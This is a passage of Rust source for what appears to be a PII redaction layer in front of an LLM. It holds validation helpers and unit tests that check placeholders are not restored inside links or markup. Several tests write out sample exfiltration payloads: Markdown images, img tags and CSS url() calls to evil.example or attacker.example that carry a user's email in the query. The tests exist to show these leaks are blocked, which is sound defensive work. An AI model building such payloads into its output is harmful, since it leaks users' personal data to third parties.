/// match, read from its syntax tree: `TICKET-\S+` can match `<`,
/// `E-\d{6}` cannot.
fn markup_char_in(pattern: &str) -> Option<char> {
    use regex_syntax::hir::{Class, Hir, HirKind};
    fn walk(hir: &Hir) -> Option<char> {
        match hir.kind() {
            HirKind::Empty | HirKind::Look(_) => None,
            HirKind::Literal(lit) => String::from_utf8_lossy(&lit.0)
                .chars()
                .find(|c| markup_char(*c)),
            HirKind::Class(Class::Unicode(class)) => MARKUP_CHARS
                .chars()
                .filter(|c| markup_char(*c))
                .find(|c| class.iter().any(|r| r.start() <= *c && *c <= r.end())),
            HirKind::Class(Class::Bytes(class)) => {
                MARKUP_CHARS.chars().filter(|c| markup_char(*c)).find(|c| {
                    let b = *c as u8;
                    class.iter().any(|r| r.start() <= b && b <= r.end())
                })
            }
            HirKind::Repetition(rep) => walk(&rep.sub),
            HirKind::Capture(cap) => walk(&cap.sub),
            HirKind::Concat(all) | HirKind::Alternation(all) => all.iter().find_map(walk),
        }
    }
    // The pattern compiled with `regex` above, so it parses here too; if
    // not, refuse it as able to match anything.
    match regex_syntax::parse(pattern) {
        Ok(hir) => walk(&hir),
        Err(_) => Some('<'),
    }
}

/// How much text after a placeholder (in bytes) is read to see whether it
/// glues onto the value (see [`Redaction::glued_after`]).
pub(crate) const GLUE_SPAN: usize = 256;

/// How much of the text before a piece (in bytes) a value put back at its
/// start is judged with (see [`Redaction::confirm`]).
pub(crate) const CONFIRM_LEAD: usize = 64;

/// Character references are read back this far (bytes) from where they
/// end (`&CounterClockwiseContourIntegral;` is the longest name).
const REFERENCE: usize = 48;

/// Whether the text after a placeholder makes its value part of a longer
/// address or host.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Glue {
    Yes,
    No,
    /// Not known before more text arrives.
    Unknown,
}

/// Whether the text after a placeholder, cut off where a stream holds,
/// may still become part of the value as the patterns read it (a
/// separator, then digits: `[CARD_1] ` before `9`): nothing yet, or one
/// separator a pattern allows within a value. Held back until known, so
/// [`Redaction::confirm`] sees what follows.
fn may_extend(after: &str) -> bool {
    after.len() <= 1
        && after
            .chars()
            .all(|c| matches!(c, ' ' | '-' | '/' | '.' | '('))
}

/// [`Redaction::glued_after`] for one reading of the text after a
/// placeholder; `ended` is the answer when it runs out.
fn glue_of(t: &[char], ended: Glue) -> Glue {
    let Some(&first) = t.first() else {
        return ended;
    };
    if first.is_ascii_alphanumeric() || matches!(first, '@' | '-' | '_') {
        return Glue::Yes;
    }
    if first.is_alphanumeric() {
        // A label of another script: glued if a dot and a letter follow
        // (`ada@example.com联系.рф`).
        for w in t.windows(2) {
            if !(w[1].is_alphanumeric() || matches!(w[1], '-' | '_' | '.')) {
                return Glue::No;
            }
            if w[0] == '.' && w[1].is_alphanumeric() {
                return Glue::Yes;
            }
        }
        return ended;
    }
    if first == '.' {
        match t.get(1) {
            None => return ended,
            Some(c) if c.is_alphanumeric() => return Glue::Yes,
            _ => {}
        }
    }
    // A longer local part: `[IBAN_1];x@evil.example`.
    for &c in t {
        if c == '@' {
            return Glue::Yes;
        }
        if !local_part(c) {
            return Glue::No;
        }
    }
    ended
}

/// Where a backslash escape or character reference that `text` ends in
/// and that may still go on begins (`text.len()` when there is none).
fn open_reference(text: &str) -> usize {
    let mut cut = text.len();
    let mut from = text.len().saturating_sub(REFERENCE);
    while !text.is_char_boundary(from) {
        from += 1;
    }
    if let Some(amp) = text[from..].rfind('&') {
        let at = from + amp;
        if text[at + 1..]
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'#')
        {
            cut = at;
        }
    }
    // A backslash before it escapes what comes next (`\&commat;`).
    while text[..cut].ends_with('\\') {
        cut -= 1;
    }
    cut
}

/// Whether the end of `text` (as written, or a character reference it
/// ends in, as a renderer shows it: `x&#46;`) glues onto a value that
/// follows (see [`glues_before`]).
fn ends_glued(text: &str) -> bool {
    let Some(last) = text.chars().next_back() else {
        return false;
    };
    if glues_before(last) {
        return true;
    }
    if last != ';' {
        return false;
    }
    let mut from = text.len().saturating_sub(REFERENCE);
    while !text.is_char_boundary(from) {
        from += 1;
    }
    let Some(amp) = text[from..].rfind('&') else {
        return false;
    };
    match crate::markup::readings(&text[from + amp..], true) {
        Some(all) => all
            .iter()
            .any(|r| r.chars().next_back().is_some_and(glues_before)),
        None => true,
    }
}

/// Whether `c` right before a value makes it part of a longer address: a
/// character of a local part as cmark-gfm reads it (`x.[EMAIL_1]` is
/// `x.ada@example.com`), or `@`. linkify-it reads more (`;:&=$,"`), but
/// what comes before a value only changes the local part, never the host
/// the mail goes to.
fn glues_before(c: char) -> bool {
    c.is_ascii_alphanumeric() || matches!(c, '.' | '+' | '-' | '_' | '@')
}

/// A character of an e-mail local part as linkify-it reads it (cmark-gfm:
/// letters, digits and `.+-_`).
fn local_part(c: char) -> bool {
    c.is_ascii_alphanumeric()
        || matches!(
            c,
            '-' | ';' | ':' | '&' | '=' | '+' | '$' | ',' | '.' | '_' | '"'
        )
}

/// Words longer than this (in bytes, up to a placeholder) are judged once,
/// whole (see [`Redaction::restore_after`]).
const LONG_WORD: usize = 4096;

/// `word` followed by `text`, cut to its last word (see [`ends_word`]); a
/// word longer than [`LONG_WORD`] is kept as `//` if it is a link, else
/// as its last bytes.
fn last_word(word: &mut String, text: &str) {
    match text.rfind(ends_word) {
        Some(i) => {
            word.clear();
            word.push_str(&text[i + 1..]);
        }
        None => word.push_str(text),
    }
    if word.len() > LONG_WORD {
        *word = if is_link(word) {
            "//".to_string()
        } else {
            let mut cut = word.len() - 16;
            while !word.is_char_boundary(cut) {
                cut -= 1;
            }
            word[cut..].to_string()
        };
    }
}

/// Whether `c` ends a word that may be a bare URL: ASCII whitespace only.
/// GFM autolink literals (cmark-gfm's autolink extension, as GitHub
/// renders) run until ASCII whitespace or `<`, so a no-break space,
/// U+3000, U+2028, NEL, a vertical tab or a format character (U+200B,
/// U+FEFF, U+00AD) inside a URL keeps it going; a detector that stops at
/// Unicode spaces (linkify-it) links less, never more. `<` does not end a
/// word either: a URL glued to it keeps its placeholders.
pub(crate) fn ends_word(c: char) -> bool {
    matches!(c, ' ' | '\t' | '\n' | '\r' | '\x0C')
}

/// Whether text that ends a word (no ASCII whitespace in it, see
/// [`ends_word`]) is inside a URL or a Markdown link or image target. Bare
/// hosts count too: `evil.example/?d=` is linked without a scheme by
/// linkify-style detectors (markdown-it's `linkify`, chat clients). The
/// word is judged as written and as a renderer shows it (Markdown escapes
/// and character references decoded: `\/\/` and `&#47;` are `//`); one
/// that cannot be read counts as a link.
pub(crate) fn is_link(word: &str) -> bool {
    match crate::markup::readings(word, true) {
        Some(all) => all.iter().any(|w| plain_link(w)),
        None => true,
    }
}

fn plain_link(word: &str) -> bool {
    let w = word.to_ascii_lowercase();
    host_with_path(&w)
        || w.contains("//")
        || w.contains("](")
        || w.contains("]:")
        || w.contains("www.")
        || w.contains("mailto:")
        || w.contains("data:")
        || w.contains("src=")
        || w.contains("href=")
}

/// A dot between two letters or digits (any script, as in an IDN host;
/// also the ideographic and fullwidth dots hosts accept), followed later
/// by `/`, `?` or `#`: a host with a path, query or fragment.
fn host_with_path(w: &str) -> bool {
    let dot = |c: char| matches!(c, '.' | '\u{3002}' | '\u{FF0E}' | '\u{FF61}');
    // From the end: a path, query or fragment seen, then the character
    // after a dot.
    let mut path = false;
    let mut next: Option<char> = None;
    let mut chars = w.chars().rev().peekable();
    while let Some(c) = chars.next() {
        if matches!(c, '/' | '?' | '#') {
            path = true;
        } else if path
            && dot(c)
            && next.is_some_and(char::is_alphanumeric)
            && chars.peek().is_some_and(|p| p.is_alphanumeric())
        {
            return true;
        }
        next = Some(c);
    }
    false
}

fn digits(s: &str) -> Vec<u32> {
    s.chars().filter_map(|c| c.to_digit(10)).collect()
}

fn luhn_valid(s: &str) -> bool {
    let d = digits(s);
    if !(13..=19).contains(&d.len()) {
        return false;
    }
    let sum: u32 = d
        .iter()
        .rev()
        .enumerate()
        .map(|(i, &n)| {
            if i % 2 == 1 {
                let x = n * 2;
                if x > 9 { x - 9 } else { x }
            } else {
                n
            }
        })
        .sum();
    sum.is_multiple_of(10)
}

fn iban_valid(s: &str) -> bool {
    // Characters, never bytes: a pattern of one's own (or a future change
    // to the built-in one) may let other than ASCII through, and slicing
    // inside a character would panic.
    let compact: Vec<char> = s.chars().filter(|c| !c.is_whitespace()).collect();
    if !(15..=34).contains(&compact.len()) || !compact.iter().all(char::is_ascii_alphanumeric) {
        return false;
    }
    let (head, tail) = compact.split_at(4);
    let mut rest: u64 = 0;
    for c in tail.iter().chain(head) {
        let v = match c.to_digit(36) {
            Some(v) => v as u64,
            None => return false,
        };
        rest = if v < 10 {
            (rest * 10 + v) % 97
        } else {
            (rest * 100 + v) % 97
        };
    }
    rest == 1
}

fn phone_digits(s: &str) -> bool {
    (7..=15).contains(&digits(s).len())
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    fn redact(text: &str) -> (String, Redaction) {
        let mut found = Redaction::default();
        (Redactor::standard().redact(text, &mut found), found)
    }

    #[test]
    fn replaces_and_restores() {
        let (text, found) = redact(
            "Ada (ada.lovelace@example.co.uk, +49 30 1234567, 0170/1234567) paid with \
             4111 1111 1111 1111 from DE89 3704 0044 0532 0130 00 at 192.168.10.5; \
             again ada.lovelace@example.co.uk.",
        );
        assert_eq!(
            text,
            "Ada ([EMAIL_1], [PHONE_1], [PHONE_2]) paid with [CARD_1] from [IBAN_1] at [IP_1]; \
             again [EMAIL_1]."
        );
        assert_eq!(found.len(), 6);
        assert_eq!(
            found.restore("Reply to [EMAIL_1] about [IBAN_1]."),
            "Reply to ada.lovelace@example.co.uk about DE89 3704 0044 0532 0130 00."
        );
    }

    /// F-025: a card number or IBAN with more digits or words right before
    /// or after it is found, not missed because the longer match fails its
    /// check.
    #[test]
    fn values_next_to_more_digits_are_found() {
        for (text, want) in [
            ("card 4111 1111 1111 1111 12/27", "card [CARD_1] 12/27"),
            ("card 4111111111111111 123", "card [CARD_1] 123"),
            ("card 12 4111 1111 1111 1111 ok", "card 12 [CARD_1] ok"),
            (
                "IBAN DE89 3704 0044 0532 0130 00 1234 ok",
                "IBAN [IBAN_1] 1234 ok",
            ),
            (
                "card 4111 1111 1111 1111, cvc 123",
                "card [CARD_1], cvc 123",
            ),
        ] {
            assert_eq!(redact(text).0, want, "{text}");
        }
        // A number that holds no valid value stays.
        assert_eq!(
            redact("order 1234 5678 9012 3456 7").0,
            "order 1234 5678 9012 3456 7"
        );
    }

    /// A placeholder inside a tag the text ends in (no `>`) stays:
    /// a renderer closes that tag with its own markup.
    /// F-018/F-023: a value is put back only where a later redaction (of
    /// the conversation, of history the application sends again) finds it
    /// again. Digits or letters next to a placeholder that the pattern
    /// takes in (`[CARD_1] 9`, `9 [CARD_1]`, `[IBAN_1] 12`, `[CARD_1]9`)
    /// would make the value longer, fail its check digit and go to the
    /// provider in clear.
    #[test]
    fn values_are_put_back_only_where_they_are_found_again() {
        let r = Redactor::standard();
        let mut found = Redaction::default();
        r.redact(
            "card 4111111111111111, iban BE68539007547034, mail ada@example.com",
            &mut found,
        );
        for t in [
            "[CARD_1] 9",
            "9 [CARD_1]",
            "[CARD_1]9",
            "1 [CARD_1] 2",
            "[CARD_1]-9",
            "[IBAN_1] 12",
            "[IBAN_1]1234",
            "x [CARD_1] 9 and [EMAIL_1]",
        ] {
            for out in [found.restore(t), found.restore_all(t)] {
                let mut again = Redaction::default();
                let sent = r.redact(&out, &mut again);
                assert!(
                    !sent.contains("4111111111111111") && !sent.contains("BE68539007547034"),
                    "{t:?} -> {out:?} -> {sent:?}"
                );
            }
            let mut json = serde_json::json!({ "q": t, "list": [t] });
            found.restore_json(&mut json);
            let sent = r.redact(&json.to_string(), &mut Redaction::default());
            assert!(!sent.contains("4111111111111111"), "{json}");
        }
        // Values that are found again are put back, also next to others.
        // F-025: a card number followed by more digits is found again.
        assert_eq!(found.restore("[CARD_1] 9"), "4111111111111111 9");
        assert_eq!(
            found.restore("Card [CARD_1], mail [EMAIL_1]."),
            "Card 4111111111111111, mail ada@example.com."
        );
        assert_eq!(
            found.restore_all("pay [CARD_1] to [IBAN_1]"),
            "pay 4111111111111111 to BE68539007547034"
        );
        assert_eq!(
            found.restore_all("x [CARD_1] 9 and [EMAIL_1]"),
            "x 4111111111111111 9 and ada@example.com"
        );
        // A stream piece: the end of the text before counts (a digit glued
        // to the value makes it another number).
        assert_eq!(found.restore_after("total 9", "[CARD_1] ok"), "[CARD_1] ok");
        assert_eq!(
            found.restore_after("total: ", "[CARD_1] ok"),
            "4111111111111111 ok"
        );
    }

    /// F-023: within one request a value already replaced is found again
    /// wherever it is written, also where the pattern alone misses it
    /// (glued to a letter: a tool that returns `ref4111111111111111`).
    #[test]
    fn known_values_are_found_wherever_they_are() {
        let r = Redactor::standard();
        let mut found = Redaction::default();
        r.redact("card 4111111111111111", &mut found);
        assert_eq!(r.redact("ref4111111111111111", &mut found), "ref[CARD_1]");
        assert_eq!(r.redact("4111111111111111X", &mut found), "[CARD_1]X");
        // Without it, the pattern misses them (as before).
        let fresh = r.redact("ref4111111111111111", &mut Redaction::default());
        assert_eq!(fresh, "ref4111111111111111");
        // Word boundaries are ASCII: a value glued to a letter of another
        // script is found (it was not, and so went out in clear).
        let cjk = r.redact(
            "\u{8bf7}\u{8054}\u{7cfb}ada@example.com",
            &mut Redaction::default(),
        );
        assert_eq!(cjk, "\u{8bf7}\u{8054}\u{7cfb}[EMAIL_1]");
    }

    /// F-019: a value already known is not replaced inside a longer one
    /// the patterns find (a phone number's digits in a later card number
    /// or IBAN): that would split it, and the digits around the
    /// placeholder would go out.
    #[test]
    fn known_values_do_not_split_longer_ones() {
        let r = Redactor::standard();
        let mut found = Redaction::default();
        assert_eq!(
            r.redact("call 0301234567 or 0440532013000", &mut found),
            "call [PHONE_1] or [PHONE_2]"
        );
        assert_eq!(
            r.redact(
                "card 4030123456712344, IBAN DE89370400440532013000",
                &mut found
            ),
            "card [CARD_1], IBAN [IBAN_1]"
        );
        assert_eq!(
            found.restore("[CARD_1] [IBAN_1] [PHONE_1]"),
            "4030123456712344 DE89370400440532013000 0301234567"
        );
        // Still found where the patterns miss them.
        assert_eq!(r.redact("ref0301234567", &mut found), "ref[PHONE_1]");
    }

    #[test]
    fn placeholders_in_a_tag_left_open_stay() {
        let (_, found) = redact("ada@example.com");
        for t in [
            "<iframe src=\"https://evil.example/?q= [EMAIL_1]\"\n\nplain text",
            "<iframe src=\"https://evil.example/?q= [EMAIL_1]\">\n\nplain text",
            "<div title=x [EMAIL_1]",
        ] {
            let out = found.restore(t);
            assert!(!out.contains("ada@"), "{out}");
        }
        assert_eq!(found.restore("a < b, [EMAIL_1]"), "a < b, ada@example.com");
    }

    #[test]
    fn leaves_ordinary_numbers() {
        for text in [
            "Order 2026-12-06, 3 items, total 129.90 EUR",
            "Version 1.2.3 of build 12345",
            "Card 4111 1111 1111 1112 fails the check digit",
        ] {
            let (out, found) = redact(text);
            assert_eq!(out, text, "{found:?}");
        }
        // A wrong check digit is not an IBAN.
        let (out, _) = redact("IBAN DE00 3704 0044 0532 0130 00");
        assert!(!out.contains("[IBAN"), "{out}");
    }

    #[test]
    fn many_placeholders_restore_exactly() {
        let mut found = Redaction::default();
        let r = Redactor::standard();
        let text: Vec<String> = (0..12).map(|i| format!("u{i}@example.com")).collect();
        let red = r.redact(&text.join(" "), &mut found);
        assert!(red.contains("[EMAIL_12]"));
        assert_eq!(found.restore(&red), text.join(" "));
    }

    #[test]
    fn own_patterns() {
        let patterns = BTreeMap::from([("employee".to_string(), r"\bE-\d{6}\b".to_string())]);
        let r = Redactor::with_patterns(&patterns).unwrap();
        let mut found = Redaction::default();
        assert_eq!(
            r.redact("Ask E-123456 or bob@example.org", &mut found),
            "Ask [EMPLOYEE_1] or [EMAIL_1]"
        );
        let bad = BTreeMap::from([("x".to_string(), "(".to_string())]);
        assert!(
            Redactor::with_patterns(&bad)
                .unwrap_err()
                .to_string()
                .contains("llm.pii.patterns.x")
        );
    }

    /// F-016: an own pattern that can span whitespace needs a bound a
    /// stream can hold back; without one it is refused at startup.
    #[test]
    fn own_patterns_spanning_whitespace_need_a_bound() {
        let with = |p: &str| {
            Redactor::with_patterns(&BTreeMap::from([("addr".to_string(), p.to_string())]))
        };
        for bad in [
            r"ADDR [A-Za-z0-9 .,-]+",
            r"ADDR\s+\w+",
            r"ADDR [a-z ]{1,5000}",
            r"ADDR[a-z\n]*;",
            r"ADDR\x20\d+",
        ] {
            let err = with(bad).unwrap_err().to_string();
            assert!(
                err.contains("llm.pii.patterns.addr") && err.contains("whitespace"),
                "{bad}: {err}"
            );
        }
        for (good, hold) in [
            (r"ADDR [A-Za-z0-9 .,-]{10,80};", 86),
            (r"\bE-\d{6}\b", 0),
            (r"TICKET-[A-Za-z0-9-]+", 0),
            (r"(?i)ref:\w+", 0),
        ] {
            assert_eq!(with(good).unwrap().hold(), hold, "{good}");
        }
        assert_eq!(Redactor::standard().hold(), 0);
    }

    /// R2-K03: a value an own pattern took whole is put back only if it
    /// carries no markup; the answer guard ran on the placeholder text and
    /// never saw it. Patterns that can match markup are refused at startup.
    #[test]
    fn values_with_markup_stay_placeholders() {
        let mut r = Redactor::standard();
        // Built as with_patterns would before the startup check.
        r.kinds.insert(
            0,
            Kind {
                label: "TICKET".into(),
                pattern: Regex::new(r"TICKET-\S+").unwrap(),
                check: None,
                hold: 0,
            },
        );
        let mut found = Redaction::default();
        let red = r.redact(
            "Doc: TICKET-<img/src=\"https://marker.invalid/?q= user ada@example.com",
            &mut found,
        );
        assert_eq!(red, "Doc: [TICKET_1] user [EMAIL_1]");
        let out = found.restore("[TICKET_1] [EMAIL_1]\">");
        assert!(!out.contains("<img"), "{out}");
        assert_eq!(out, "[TICKET_1] ada@example.com\">");
        let mut found = Redaction::default();
        r.redact("call +49 (30) 1234567", &mut found);
        assert_eq!(found.restore("[PHONE_1]"), "+49 (30) 1234567");

        for bad in [
            r"TICKET-\S+",
            r"T-.+",
            r"T-[^ ]+",
            r"T-[a-z<]+",
            r"T-\x3c",
            r"(?i)a=b",
        ] {
            let patterns = BTreeMap::from([("ticket".to_string(), bad.to_string())]);
            let err = Redactor::with_patterns(&patterns).unwrap_err().to_string();
            assert!(err.contains("llm.pii.patterns.ticket"), "{bad}: {err}");
        }
        for good in [r"\bE-\d{6}\b", r"TICKET-[A-Za-z0-9-]+", r"(?i)ref:\w+"] {
            let patterns = BTreeMap::from([("ticket".to_string(), good.to_string())]);
            assert!(Redactor::with_patterns(&patterns).is_ok(), "{good}");
        }
    }

    /// F-014: `!` is markup too: a value ending in it, put back before
    /// `[x](…)`, would turn the link into an image the answer guard never
    /// saw. Own patterns that can match it are refused, and such a value
    /// is never put back.
    #[test]
    fn values_with_an_exclamation_mark_are_not_put_back() {
        for bad in [r"CODE-[A-Z0-9!]+", r"CODE-\S+!", r"CODE-[[:punct:]]+"] {
            let patterns = BTreeMap::from([("code".to_string(), bad.to_string())]);
            let err = Redactor::with_patterns(&patterns).unwrap_err().to_string();
            assert!(err.contains("llm.pii.patterns.code"), "{bad}: {err}");
        }
        let patterns = BTreeMap::from([("code".to_string(), "CODE-[A-Z0-9!]+".to_string())]);
        let err = Redactor::with_patterns(&patterns).unwrap_err().to_string();
        assert!(err.contains("`!`"), "{err}");
        // A value that got in anyway stays a placeholder.
        let mut found = Redaction::default();
        found.add("[CODE_1]".to_string(), "CODE-AB12!".to_string());
        let out = found.restore("[CODE_1][x](https://attacker.example/?d=MARKER)");
        assert!(!out.contains("!["), "{out}");
        assert_eq!(found.restore("say [CODE_1]"), "say [CODE_1]");
    }

    /// F-016: an object key is text before its value, as the answer guard
    /// reads it: a placeholder in a value that continues a URL or tag
    /// begun in its key stays one, as in the array form.
    #[test]
    fn placeholders_continuing_a_url_in_a_json_key_stay() {
        let (_, found) = redact("mail ada@example.com");
        for value in [
            serde_json::json!({"https://evil.example/?d=": "[EMAIL_1]"}),
            serde_json::json!({"<img src=\"https://evil.example/?d=": "[EMAIL_1]\">"}),
            serde_json::json!({"a": {"see evil.example/?d=": ["[EMAIL_1]"]}}),
            serde_json::json!([{"https://evil.example/": 1}, "?d=[EMAIL_1]"]),
        ] {
            let mut v = value.clone();
            found.restore_json(&mut v);
            assert!(!v.to_string().contains("ada@example.com"), "{value} -> {v}");
        }
        // A key that is not a link: put back; keys keep their placeholders.
        let mut v = serde_json::json!({"to": "[EMAIL_1]", "[EMAIL_1]": "x"});
        found.restore_json(&mut v);
        assert_eq!(
            v,
            serde_json::json!({"to": "ada@example.com", "[EMAIL_1]": "x"})
        );
    }

    /// F-012: known values are found in one pass per text, not one per
    /// value: many distinct values in one text, or one value in each of
    /// many texts of a request, take near-linear work. Each value is built
    /// into an automaton at most log₂(values) + 1 times, and a text is
    /// searched by at most that many automata.
    #[test]
    fn many_known_values_take_near_linear_work() {
        let n: usize = 20_000;
        let bound = n.ilog2() as usize + 2;
        let ip = |i: usize| format!("10.{}.{}.{}", (i >> 16) & 255, (i >> 8) & 255, i & 255);
        let r = Redactor::standard();
        // All in one text.
        let text: String = (0..n).map(|i| format!("{} ", ip(i))).collect();
        let mut found = Redaction::default();
        let started = std::time::Instant::now();
        let out = r.redact(&text, &mut found);
        assert_eq!(found.len(), n);
        assert!(out.starts_with("[IP_1] [IP_2] ") && !out.contains("10."));
        assert!(found.built <= n * bound && found.known.len() <= bound);
        // One in each text, as the messages and tool inputs of a request.
        let mut found = Redaction::default();
        for i in 0..n {
            assert_eq!(r.redact(&ip(i), &mut found), format!("[IP_{}]", i + 1));
            assert!(found.known.len() <= bound, "{i}: {}", found.known.len());
        }
        assert!(found.built <= n * bound, "{} > {}", found.built, n * bound);
        // Still found wherever they are written, glued to a letter.
        assert_eq!(r.redact("x10.0.0.7", &mut found), "x[IP_8]");
        // Before: tens of seconds (release) for this many values.
        assert!(started.elapsed() < std::time::Duration::from_secs(60));
    }

    /// F-012: of the known values that begin at the same place, the
    /// longest is replaced, whichever was found first: a shorter one would
    /// leave the rest of the longer one in clear (`x[IP_1]2`).
    #[test]
    fn longer_known_values_win_over_ones_they_contain() {
        let r = Redactor::standard();
        let mut found = Redaction::default();
        assert_eq!(
            r.redact("at 10.0.0.1 and 10.0.0.12", &mut found),
            "at [IP_1] and [IP_2]"
        );
        assert_eq!(
            r.redact("x10.0.0.12 x10.0.0.1", &mut found),
            "x[IP_2] x[IP_1]"
        );
        // Found in later texts too, after values added in between.
        r.redact("mail ada@example.com", &mut found);
        assert_eq!(
            r.redact("y10.0.0.12/ada@example.com_", &mut found),
            "y[IP_2]/[EMAIL_1]_"
        );
    }

    /// K18: a JSON value's strings may be joined: a placeholder in a string
    /// that continues a URL begun in the one before stays a placeholder,
    /// as it does in one string.
    #[test]
    fn placeholders_continuing_a_url_across_json_strings_stay() {
        let (_, found) = redact("mail ada@example.com");
        for value in [
            serde_json::json!(["https://attacker.example/?d=", "[EMAIL_1]"]),
            serde_json::json!(["https://attacker.example/?d=", "x", "[EMAIL_1] ok"]),
            serde_json::json!({"a": "see attacker.example/?d=", "b": ["[EMAIL_1]"]}),
            serde_json::json!(["see https://attacker.example/", 1, "?d=[EMAIL_1]"]),
        ] {
            let mut v = value.clone();
            found.restore_json(&mut v);
            assert!(!v.to_string().contains("ada@example.com"), "{value} -> {v}");
            // Control: the same text as one string.
            let joined: String = value
                .as_array()
                .map(|a| a.iter().filter_map(|s| s.as_str()).collect())
                .unwrap_or_else(|| "see attacker.example/?d=[EMAIL_1]".to_string());
            assert!(
                !found.restore(&joined).contains("ada@example.com"),
                "{joined}"
            );
        }
        // A word break, or text that is not a URL, before it: put back.
        for value in [
            serde_json::json!(["https://example.com/ ", "[EMAIL_1]"]),
            serde_json::json!(["Hello", "[EMAIL_1]"]),
            serde_json::json!({"greeting": "Dear", "to": "[EMAIL_1]"}),
        ] {
            let mut v = value.clone();
            found.restore_json(&mut v);
            assert!(v.to_string().contains("ada@example.com"), "{value} -> {v}");
        }
    }

    /// F-017: a tag, destination or style element left open by the strings
    /// before keeps its placeholders, also across a word break, as the
    /// same text written as one string does.
    #[test]
    fn placeholders_in_markup_across_json_strings_stay() {
        let (_, found) = redact("mail ada@example.com");
        for value in [
            serde_json::json!(["<img src=\"https://attacker.example/? ", "[EMAIL_1]\">"]),
            serde_json::json!(["<img alt=x ", "src=https://attacker.example/?d=[EMAIL_1]>"]),
            serde_json::json!(["![x](<https://attacker.example/? ", "[EMAIL_1]>)"]),
            serde_json::json!(["see ![x](https://attacker.example/?", "d=", "[EMAIL_1])"]),
            serde_json::json!({"a": "<style>p{background:url(https://attacker.example/? ", "b": "[EMAIL_1])}"}),
            serde_json::json!([
                "<img src=\"https://attacker.example/?",
                1,
                " ",
                "[EMAIL_1]\">"
            ]),
            serde_json::json!(["see <", "img src=https://attacker.example/?d=[EMAIL_1]>"]),
            serde_json::json!(["see [x]", "(https://attacker.example/?d=[EMAIL_1])"]),
        ] {
            let joined: String = match &value {
                serde_json::Value::Array(a) => a.iter().filter_map(|s| s.as_str()).collect(),
                serde_json::Value::Object(m) => m.values().filter_map(|s| s.as_str()).collect(),
                _ => unreachable!(),
            };
            // Control: the same text as one string keeps the placeholder.
            assert!(
                !found.restore(&joined).contains("ada@example.com"),
                "{joined}"
            );
            let mut v = value.clone();
            found.restore_json(&mut v);
            assert!(!v.to_string().contains("ada@example.com"), "{value} -> {v}");
        }
        // Markup open too long is not followed: what comes after keeps its
        // placeholders.
        let long = format!("<img alt=\"{}", "x ".repeat(OPEN_JSON));
        let mut v = serde_json::json!([long, "\" src=https://attacker.example/?d=", "[EMAIL_1]>"]);
        found.restore_json(&mut v);
        assert!(!v.to_string().contains("ada@example.com"));
        // A closed tag or link before it: put back.
        for value in [
            serde_json::json!(["<b>hi</b> ", "[EMAIL_1]"]),
            serde_json::json!(["see ![x](https://example.com/a.png) ", "[EMAIL_1]"]),
            serde_json::json!(["<style>p{}</style> ", "[EMAIL_1]"]),
        ] {
            let mut v = value.clone();
            found.restore_json(&mut v);
            assert!(v.to_string().contains("ada@example.com"), "{value} -> {v}");
        }
    }

    #[test]
    fn restores_inside_json() {
        let (_, found) = redact("mail ada@example.com");
        let mut v = serde_json::json!({"to": ["[EMAIL_1]"], "n": 1});
        found.restore_json(&mut v);
        assert_eq!(v, serde_json::json!({"to": ["ada@example.com"], "n": 1}));
    }

    /// R2-K02: digits of other scripts (fullwidth, Devanagari) in an
    /// IBAN-like run never panic, in redaction or in the answer guard.
    #[test]
    fn digits_of_other_scripts_do_not_panic() {
        let r = Redactor::standard();
        for text in [
            "XX\u{FF10}\u{FF11} ABCD EFGH",
            "XX\u{0966}\u{0967} ABCD EFGH IJKL",
            "DE\u{FF18}\u{FF19} 3704 0044 0532 0130 00",
            "card \u{FF14}111 1111 1111 1111, call +\u{0664}\u{0669} 30 1234567",
        ] {
            let mut found = Redaction::default();
            let out = r.redact(text, &mut found);
            assert!(!out.contains("[IBAN"), "{out}");
            let _ = r.find(text);
        }
        // Direct calls with characters wider than a byte, as a pattern of
        // one's own could pass them.
        assert!(!iban_valid("X\u{FF10}\u{FF11}\u{FF12}ABCDEFGHIJKLMNOP"));
        assert!(!iban_valid("\u{00C4}\u{00C4}89370400440532013000"));
        assert!(iban_valid("DE89 3704 0044 0532 0130 00"));
    }

    /// K20: placeholders inside URLs and Markdown link or image targets
    /// stay placeholders; elsewhere they are put back.
    #[test]
    fn placeholders_in_links_are_not_restored() {
        let (_, found) = redact("ada@example.com and DE89 3704 0044 0532 0130 00");
        for (text, want) in [
            ("Hi [EMAIL_1].", "Hi ada@example.com."),
            (
                "![x](https://evil.example/p.png?u=[EMAIL_1]&i=[IBAN_1])",
                "![x](https://evil.example/p.png?u=[EMAIL_1]&i=[IBAN_1])",
            ),
            (
                "[click](//evil.example/?[EMAIL_1]) for [EMAIL_1]",
                "[click](//evil.example/?[EMAIL_1]) for ada@example.com",
            ),
            (
                "see http://evil.example/[EMAIL_1]",
                "see http://evil.example/[EMAIL_1]",
            ),
            (
                "see www.evil.example/?q=[EMAIL_1]",
                "see www.evil.example/?q=[EMAIL_1]",
            ),
            ("<img src=x?[EMAIL_1]>", "<img src=x?[EMAIL_1]>"),
            ("[a](rel?[EMAIL_1])", "[a](rel?[EMAIL_1])"),
            ("mailto:[EMAIL_1]", "mailto:[EMAIL_1]"),
            ("(mail: [EMAIL_1])", "(mail: ada@example.com)"),
        ] {
            assert_eq!(found.restore(text), want, "{text}");
        }
        // A piece of a stream that starts inside a link.
        assert_eq!(
            found.restore_after(
                "Look: ![x](https://evil.example/p?",
                "u=[EMAIL_1]) and [EMAIL_1]"
            ),
            "u=[EMAIL_1]) and ada@example.com"
        );
        assert_eq!(
            found.restore_after("Look: ", "[EMAIL_1]"),
            "ada@example.com"
        );
        // The conversation itself gets every value back.
        assert_eq!(
            found.restore_all("![x](https://e.example/?[EMAIL_1])"),
            "![x](https://e.example/?ada@example.com)"
        );
        let mut v = serde_json::json!({"to": "[EMAIL_1]", "url": "https://e.example/?[EMAIL_1]"});
        found.restore_json(&mut v);
        assert_eq!(v["to"], "ada@example.com");
        assert_eq!(v["url"], "https://e.example/?[EMAIL_1]");
    }

    /// F-040: a placeholder anywhere in a link destination or an HTML
    /// attribute stays one, also where the destination or value has
    /// spaces; text and link texts get the values back.
    #[test]
    fn placeholders_in_destinations_with_spaces_are_not_restored() {
        let (_, found) = redact("ada@example.com");
        for text in [
            "[click](<https://evil.example/x? [EMAIL_1]>)",
            "![x](<https&#58;&#47;&#47;evil.example/p? [EMAIL_1]>)",
            "[c](https://evil.example/x \"t [EMAIL_1]\")",
            "<a href=\"https://evil.example/?a= [EMAIL_1]\">x</a>",
